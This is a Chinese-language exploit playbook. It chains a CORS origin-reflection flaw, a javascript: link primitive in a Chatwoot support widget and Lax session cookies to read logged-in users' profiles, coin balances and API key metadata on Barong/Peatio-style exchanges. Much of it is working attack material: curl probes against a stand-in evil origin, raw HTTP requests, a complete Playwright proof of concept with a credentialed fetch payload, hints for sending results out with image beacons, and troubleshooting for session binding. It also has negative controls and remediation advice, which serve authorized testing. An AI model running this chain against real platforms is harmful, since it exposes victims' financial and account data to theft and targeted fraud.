# CORS 任意 Origin 反射 + 同站 `javascript:` 脚本原语 → 跨源读会员资料/余额/API Key

> 适用：交易/C2C 平台的会员 API（Barong/Peatio 系或同类）对 `Origin` 逐字反射且 `Allow-Credentials: true`，
> 同时同一注册域下存在可在站点源执行 `javascript:` 的页面（公开 Chatwoot widget 是典型）。
> 效果：受害者只要在会员域处于登录态并点开一条构造链接，脚本即在其同站上下文中读回会员资料、全部币种余额、API Key 元数据。

## 0. 链路一句话

`support.<domain>` 上的脚本执行原语（widget `#/article?link=javascript:`）
+ `support → exchange` 属同站（会话 Cookie 无 SameSite / 默认 Lax，同站放行）
+ `exchange` 逐字反射 `Origin: https://support.<domain>` 且 `ACAC: true`
= 攻击者脚本以受害者身份跨源读 `exchange` 会员 API。

## 1. 前置条件（缺一不可）

1. **CORS 侧**：任意 `Origin` 被逐字反射进 `Access-Control-Allow-Origin`，并同时返回 `Access-Control-Allow-Credentials: true`；可带 `Access-Control-Expose-Headers: total, page, x-csrf-token`。
2. **会话侧**：会话 Cookie 无 `SameSite` 属性（浏览器按 Lax 处理）或缺 `Secure`；且会话与 IP/UA 绑定较弱或可在同出口复现。
3. **原语侧**：同注册域内某页面把可控参数原样写入**无 sandbox** 的 iframe `src`，`javascript:` 伪协议可在该站点源执行。Chatwoot ≤4.18.0 widget 的 `ArticleViewer.vue` → `IframeLoader` 即为此（`#/article?link=`）；4.19.1 修复补丁 #16529。
4. **受害者**已在 API 域登录，且**顶部文档由 support 域打开**（同站）。第三方页跨源 iframe 嵌入 widget 时顶层站点是攻击者域，Lax Cookie 不携带（实测 401）——这是最容易踩的坑。
5. widget 的 `website_token` 是公开值（嵌在任意客户站页面里），攻击者无需任何账号。

## 2. 步骤一：判 CORS 是否反射（无凭据即可）

```bash
API=https://exchange.<domain>
curl -si "$API/api/v2/barong/resource/users/me" -H 'Origin: https://support.<domain>'
curl -si "$API/api/v2/barong/resource/users/me" -H 'Origin: https://zzq-evil.example'
```

判据：两次响应的 `access-control-allow-origin` 分别**逐字等于**上面两个 Origin（不限于同站），并且都有
`access-control-allow-credentials: true`、`access-control-expose-headers: total, page, x-csrf-token`。

匿名 `OPTIONS` 预检也可放行任意方法与 `x-csrf-token` 头：

```http
OPTIONS /api/v2/barong/resource/users/me HTTP/1.1
Host: exchange.<domain>
Origin: https://support.<domain>
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: content-type,x-csrf-token
```

预期 `200` + `access-control-allow-methods: PUT, GET, POST, DELETE, PATCH`。

同时看登录响应的 Cookie 属性：

```http
POST /api/v2/barong/identity/sessions HTTP/1.1
Host: exchange.<domain>
Content-Type: application/json

{"email":"<victim-or-test-account>","password":"<REDACTED>","otp_code":"<现算 TOTP>"}
```

预期 `200`：

```
Set-Cookie: _barong_session=<REDACTED>; path=/; expires=+24h; HttpOnly   ← 无 Domain/Secure/SameSite
Set-Cookie: ex5_did=<REDACTED>; Domain=.<domain>; SameSite=Lax; Secure; HttpOnly
```

## 3. 步骤二：判同站脚本原语（无害探针）

```bash
# 取公开 widget 页面与匿名 authToken
curl -s "https://support.<domain>/widget?website_token=<WT>" -o widget.html
grep -o "window.authToken='[^']*'" widget.html
```

浏览器（手工或 Playwright）打开：

```
https://support.<domain>/widget?website_token=<WT>#/article?link=javascript%3Adocument.title%3D'ZORG'
```

若 `document.title === 'ZORG'`（或在子 frame 的 `location.origin === 'null'` 但 `document.domain` 为 support 域），说明 `javascript:` 在该站点源执行。
阴性对照：`link=about:blank` → 无执行；`link=data:text/html,<script>...</script>` → opaque origin，无法访问父文档。

## 4. 步骤三：端到端（Playwright 参考实现）

```python
# pip install playwright
# 注意：env 内剥离 http_proxy/https_proxy，保证与登录同出口 IP（Barong validate_session! 校验 IP /16 与 UA 精确相等）
import os, json, urllib.parse
from playwright.sync_api import sync_playwright

SUP  = "https://support.<domain>"
API  = "https://exchange.<domain>"
WT   = "<PUBLIC_WEBSITE_TOKEN>"
UA   = "<与登录完全一致的 UA>"

payload = """
(async()=>{
  const out={};
  const g=async(u,n)=>{try{
    const r=await fetch(u,{credentials:'include'});
    const t=await r.text();
    out[n]={status:r.status,len:t.length,body:t.slice(0,3000)};
  }catch(e){out[n]={err:String(e)}}};
  await g('%s/api/v2/barong/resource/users/me','me');
  await g('%s/api/v2/peatio/account/balances','balances');
  await g('%s/api/v2/barong/resource/api_keys','keys');
  await g('%s/api/v2/barong/resource/withdraws','withdraws');
  console.log('ZORG|'+JSON.stringify(out));
  document.title='ZORG-DONE';
})()
""" % (API, API, API, API)

url = SUP + "/widget?website_token=" + WT + "#/article?link=" + \
      urllib.parse.quote("javascript:" + payload, safe='')

with sync_playwright() as p:
    b  = p.chromium.launch(headless=True)
    ct = b.new_context(user_agent=UA)
    ct.add_cookies([
        {"name":"_barong_session","value":"<REDACTED>","domain":"exchange.<domain>",
         "path":"/","httpOnly":True,"secure":False,"sameSite":"Lax"},
        {"name":"ex5_did","value":"<REDACTED>","domain":".<domain>",
         "path":"/","httpOnly":True,"secure":True,"sameSite":"Lax"},
    ])
    pg = ct.new_page()
    pg.on("console", lambda m: print("CONSOLE:", m.text))
    pg.on("request", lambda r: print("REQ:", r.method, r.url))
    pg.goto(url, wait_until="load")
    pg.wait_for_timeout(8000)
    b.close()
```

（会话值可用真实登录流程在同进程内取得，避免跨进程 session 失效：Barong 绑定 `user_ip` + `user_agent`。）

参考 payload 的关键点：`credentials:'include'`；顺序无所谓但建议先 `users/me` 确认会话；结果 `console.log('ZORG|'+JSON)` 便于取证；外发形式可换 `new Image().src`/`navigator.sendBeacon`（需授权）。

## 5. 判据（阳性必须同时满足）

| 项 | 期望 |
|---|---|
| 注入帧内请求头 `Origin` | 必须是 `https://support.<domain>`（不是 `null`） |
| `Sec-Fetch-Site` | `same-site` |
| 请求 `Cookie` | 含受害者会话 Cookie（CDP `requestWillBeSentExtraInfo` 可见） |
| 响应 ACAO / ACAC | 反射 support 源 / `true` |
| `users/me` | `200`，包含真实 email/uid/role/level/OTP 状态 |
| `balances` | `200`，全币种余额 JSON |
| `api_keys` | `200`，kid/scope/state 元数据（secret 不在响应内） |

## 6. 阴性对照（不做会误判）

- 同一 URL 但 payload 用 `credentials:'omit'` → `401 {"errors":["authz.invalid_session"]}`，且请求**无 Cookie 头**（36B 空响应体是典型体积）。
- 全新无 Cookie context 跑同一 payload → `401`，零数据。
- `link=about:blank` → 0 条 console、0 条跨源请求（证明确实是 `link` 引入的执行，而非环境自带身份）。
- 若三条阴性对照任一条返回了数据，说明 200 来自环境/代理注入的身份，不是这条链，结论作废。

## 7. 失败常见原因

| 现象 | 原因 |
|---|---|
| 注入帧里请求 401，但手工 curl 带 cookie 是 200 | 顶部文档不是 support 域（跨源 iframe 嵌入），Lax cookie 不携带 |
| 401 且 Cookie 头缺失 | 未 `credentials:'include'`；或 cookie domain/path/secure 属性与真实登录不一致（`secure=True` 而站点是 http 等） |
| 401 `authz.invalid_session` 但 cookie 已带 | 出口 IP 不在登录时的 /16 内，或 UA 不完全一致（`validate_session!` 严格比对）；代理 IP 池切换是主因，需 `auto_off`/剥离代理环境变量 |
| cookie 明明有效却失效 | 会话跨进程/跨流程复用；应在同一进程内先登录再注入 |
| `console.log` 无输出、页面白屏 | widget 加了 sandbox、页面加了 CSP `script-src`/`frame-src`，或 `javascript:` 被路由守卫拦截 |
| 请求 Origin 显示 `null` | 用 `data:`/`blob:` 文档执行；必须让 `javascript:` 落在 support 源文档内 |
| widget 页面 404/无 authToken | `website_token` 失效或非该站点；重新从客户站嵌入脚本里取 |

## 8. 边界：只读，不能升级为跨源写（已证否，别浪费时间）

`Access-Control-Expose-Headers` 里出现 `x-csrf-token` **不代表能拿到 token**：抓包复核全部认证响应只有 ACAO/ACAC/Expose-Headers 三个 CORS 头，**实际并不存在 `x-csrf-token` 响应头**。

源码依据（Barong）：
- `lib/barong/authorize.rb`：所有写动词强制 `headers['X-CSRF-Token'] == session[:csrf_token]`，缺失/不符均 401。
- `app/api/v2/identity/utils.rb`：token 由 `SecureRandom.hex(10)` 生成，仅存服务端 session，只在 login/session 响应体经 `UserWithFullInfo` 回显；`GET /resource/users/me` 不暴露。
- 敏感写还有二次门槛：改密需 `old_password`，建 API Key / 关 OTP 需 TOTP，`/identity/users/access` 需 `whitelink_token`，删账号需 password。

结论：JS 取不到 CSRF token，也缺 old_password/TOTP → **跨源写 / 账号接管 / 提现不成立**。可达写面仅低影响的 `PUT /resource/users/me`（data 字段）、profiles（KYC 资料）、labels 等。

## 9. 修复建议

1. API 侧不要反射请求 Origin，只白名单固定前端源；`Allow-Credentials` 仅对白名单源开启；预检同样做来源校验。
2. 会话 Cookie 加 `SameSite=Strict`（或至少 Lax）+ `Secure` + `HttpOnly`；避免 `Domain=.<父域>` 覆盖面过宽。
3. 前端把 `link` 参数白名单化（只允许 `https:`），iframe 加 `sandbox`（不带 `allow-same-origin`）。
4. 升级 Chatwoot 到 ≥4.19.1（含 #16529 修复）。

## 10. 影响定级

high（机密性）：受害者点开一条公开 token 构造的链接即泄露真实邮箱、uid、角色/等级/OTP 状态、全部币种余额、API Key 元数据（kid/scope/state）。余额与资产结构可直接用于定向诈骗；API Key kid/scope 可辅助社工与密钥滥用。无服务器/数据库权限，无可登记的脚本驻留入口（纯客户端脚本 + CORS 配置缺陷），唯一可复用入口就是这条 URL 本身。
